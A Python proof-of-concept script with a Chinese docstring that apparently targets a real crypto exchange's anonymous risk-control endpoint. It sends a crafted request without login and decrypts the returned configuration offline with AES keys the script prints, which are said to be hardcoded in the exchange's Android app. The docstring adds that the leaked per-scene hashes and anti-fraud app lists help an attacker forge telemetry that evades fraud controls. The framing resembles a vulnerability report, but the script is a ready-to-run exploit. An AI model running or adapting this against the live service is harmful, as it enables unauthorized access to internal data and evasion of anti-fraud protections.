#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MEXC Dolos 风控配置匿名读取 + 离线解密（info-expose / medium）
============================================================
漏洞：POST /ucgateway/device_api/dolos/all_biz_config 只需要按 APK 内精确的 snake_case DTO
      + mhash=MD5(mtoken)，即可零 Cookie / 零登录态拿到 code:0 与约 19.5KB Base64 密文；
      密文用 APK 内硬编码 DEV_AES_KEY 按「前 12 字节 IV + AES-256-GCM」可完全离线解开。

前置
----
1) 目标可达；本批 www.mexc.com 边缘（Akamai）对部分出口整站 403，改打同后端镜像 www.mexc.co，
   或换出口回 .com。两者 /ucgateway 后端一致（/ucenter/api/invite_code_info 阳性对照可证）。
2) python3 + requests + cryptography。
3) APK 硬编码密钥：DEV_AES_KEY = 2c4aa96ebd9a45f5b8cabee7c6685416
   （MEXC Android APK com.mexcpro.client 6.81.1，classes*.dex 内 xh/a.java 的 const-string）。
   注意：同 APK 里另一把 webAES=1b8c71b668084dda9dc0285171ccf753 解不开本响应，别用错。

请求契约（缺一不可，这就是「门」）
--------------------------------
POST https://<host>/ucgateway/device_api/dolos/all_biz_config?mhash=<md5(mtoken)>
Content-Type: application/json;charset=UTF-8
{"ts":<ms>,"type":1,"platform_type":2,"product_type":0,
 "app_v":"6.81.1","sdk_v":"1.0.0","mtoken":""}
=> 200 {"data":"W32EOpRf+XlY1BlvEsk5CW1YxuCy...","code":0,"msg":"success","timestamp":...}

判据
----
阳性：code==0 且 data 非空 Base64，base64 解码后 len≈19536，前 12B 当 IV 用 DEV_AES_KEY
      做 AES-256-GCM 解密成功，得到 14622 字节 JSON 数组（36 个 scene，每个含 parameters /
      chash / overdue=86400 / data_upload=1，scene2、3 带 96 个包名的 applist）。
阴性（必须打，否则 code0 可能是无条件放行）：
      - 同 URL 同 mhash，body 改成 {}                       => {"code":33333,"msg":"参数错误"}
      - mhash 改成随机 md5                                  => 33333
      - 字段写成驼峰 / m_token（在 /dolos/config 上）        => 33333
      - /dolos/config（不同路径，带 scene:-1）               => 33333（该端点仍 fail-closed）
token 无关性：mtoken 分别取 ""、32 个 'f' 的哨兵串、随机 32 hex，返回的 data 逐字相同
      （说明这是匿名契约，不是某个真实 mToken 的产物）。

失败常见原因
-----------
- 403 Access Denied（HTML, edgesuite）: 出口被边缘拦，不是应用拒绝 → 换 www.mexc.co 镜像或换出口。
- 33333 参数错误: DTO 字段名/类型不精确（camelCase、m_token、scene 混入、ts 非毫秒整数等）。
- 解密 InvalidTag: base64 padding 处理错 / IV 取成 16 字节 / 用了 webAES 那把密钥 / 对旧响应解新 key。
- 只看到 code0 没做阴性对照: 不能判定为漏洞（需空 body 仍 33333 证明是契约开门）。

边界
----
泄露物是风控内部逻辑（采集字段矩阵、逐场景 chash、虚拟摄像头/换脸/投屏类反欺诈 App 清单），
不是用户数据，单条按 info-expose/medium。与「匿名伪造 dolos/report 遥测」条目叠加后，
攻击者掌握各 scene 正确 chash 与字段集，可投递更"合法"的风险遥测以规避风控。

用法
----
python3 mexc_dolos_all_biz_config_anon_decrypt.py --host https://www.mexc.co
python3 mexc_dolos_all_biz_config_anon_decrypt.py --host https://www.mexc.co --neg --save out.json
"""
import argparse, base64, hashlib, json, os, sys, time

try:
    import requests
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except ImportError:
    sys.exit("pip install requests cryptography")

DEV_AES_KEY = "2c4aa96ebd9a45f5b8cabee7c6685416"   # APK xh/a.java 硬编码
WEB_AES_KEY = "1b8c71b668084dda9dc0285171ccf753"   # 同 APK 另一把，解不开本响应（反例）
PATH = "/ucgateway/device_api/dolos/all_biz_config"

UA = ("Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36")


def dto(mtoken=""):
    return {"ts": int(time.time() * 1000), "type": 1, "platform_type": 2,
            "product_type": 0, "app_v": "6.81.1", "sdk_v": "1.0.0", "mtoken": mtoken}


def post(host, body, mtoken="", proxy=None, timeout=30):
    s = requests.Session()
    s.trust_env = False                      # 有系统/记录代理时避免被吞；要代理就显式传 --proxy
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    url = host.rstrip("/") + PATH
    r = s.post(url, params={"mhash": hashlib.md5(mtoken.encode()).hexdigest()},
               data=body if isinstance(body, str) else json.dumps(body),
               headers={"Content-Type": "application/json;charset=UTF-8",
                        "Accept": "application/json, text/plain, */*",
                        "User-Agent": UA},
               timeout=timeout, allow_redirects=False)
    return r.status_code, r.text


def decrypt(data_b64, key=DEV_AES_KEY):
    b = base64.b64decode(data_b64 + "=" * (-len(data_b64) % 4))
    pt = AESGCM(key.encode()).decrypt(b[:12], b[12:], None)   # 前 12 字节 IV
    return json.loads(pt), b


def summarize(cfg):
    print("scenes=%d" % len(cfg))
    for x in cfg:
        ch = (x.get("chash") or "")[:16]
        print("  scene=%-3s params=%-3d chash=%s overdue=%s data_upload=%s applist=%s"
              % (x.get("scene"), len(x.get("parameters") or []), ch,
                 x.get("overdue"), x.get("data_upload"),
                 len(x.get("applist") or []) or "-"))
    s1 = next((x for x in cfg if x.get("scene") == 1), None)
    if s1:
        print("\nscene1 采集字段(%d): %s" % (len(s1["parameters"]), ",".join(s1["parameters"])))
    s2 = next((x for x in cfg if x.get("applist")), None)
    if s2:
        print("\n反欺诈 applist(%d) 示例: %s" % (len(s2["applist"]), ", ".join(s2["applist"][:12])))
    assert all(x.get("overdue") == 86400 for x in cfg), "overdue 不符合"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="https://www.mexc.co")
    ap.add_argument("--key", default=DEV_AES_KEY)
    ap.add_argument("--token", default="", help='mtoken，默认空；可试哨兵 "f"*32 / 随机 32hex')
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--neg", action="store_true", help="加打空 body 与错误 mhash 阴性对照")
    ap.add_argument("--save", default=None)
    a = ap.parse_args()

    code, txt = post(a.host, dto(a.token), mtoken=a.token, proxy=a.proxy)
    print("[*] POST %s%s?mhash=md5(%r) -> %s (%dB)" % (a.host, PATH, a.token, code, len(txt)))
    if code != 200 or '"code":0' not in txt.replace(" ", ""):
        print("[!] 未取得 code:0，前 300B:\n%s" % txt[:300]); return 1
    js = json.loads(txt)
    data = js["data"]
    print("[+] code=0 data_len=%d" % len(data))

    cfg, raw = decrypt(data, a.key)
    print("[+] 解密 OK: 密文 %dB -> 明文 %dB JSON" % (len(raw), len(json.dumps(cfg))))
    summarize(cfg)
    if a.save:
        open(a.save, "w", encoding="utf-8").write(json.dumps(cfg, ensure_ascii=False, indent=2))
        print("[+] 已保存 %s" % os.path.abspath(a.save))

    if a.neg:
        c2, t2 = post(a.host, "{}", mtoken=a.token, proxy=a.proxy)
        print("[-] 空 body  -> %s %s" % (c2, t2[:120]))
        s = requests.Session(); s.trust_env = False
        if a.proxy:
            s.proxies = {"http": a.proxy, "https": a.proxy}
        r3 = s.post(a.host.rstrip("/") + PATH, params={"mhash": hashlib.md5(b"x").hexdigest()},
                    data=json.dumps(dto(a.token)),
                    headers={"Content-Type": "application/json;charset=UTF-8", "User-Agent": UA},
                    timeout=30)
        print("[-] 错误 mhash-> %s %s" % (r3.status_code, r3.text[:120]))
    return 0


if __name__ == "__main__":
    sys.exit(main())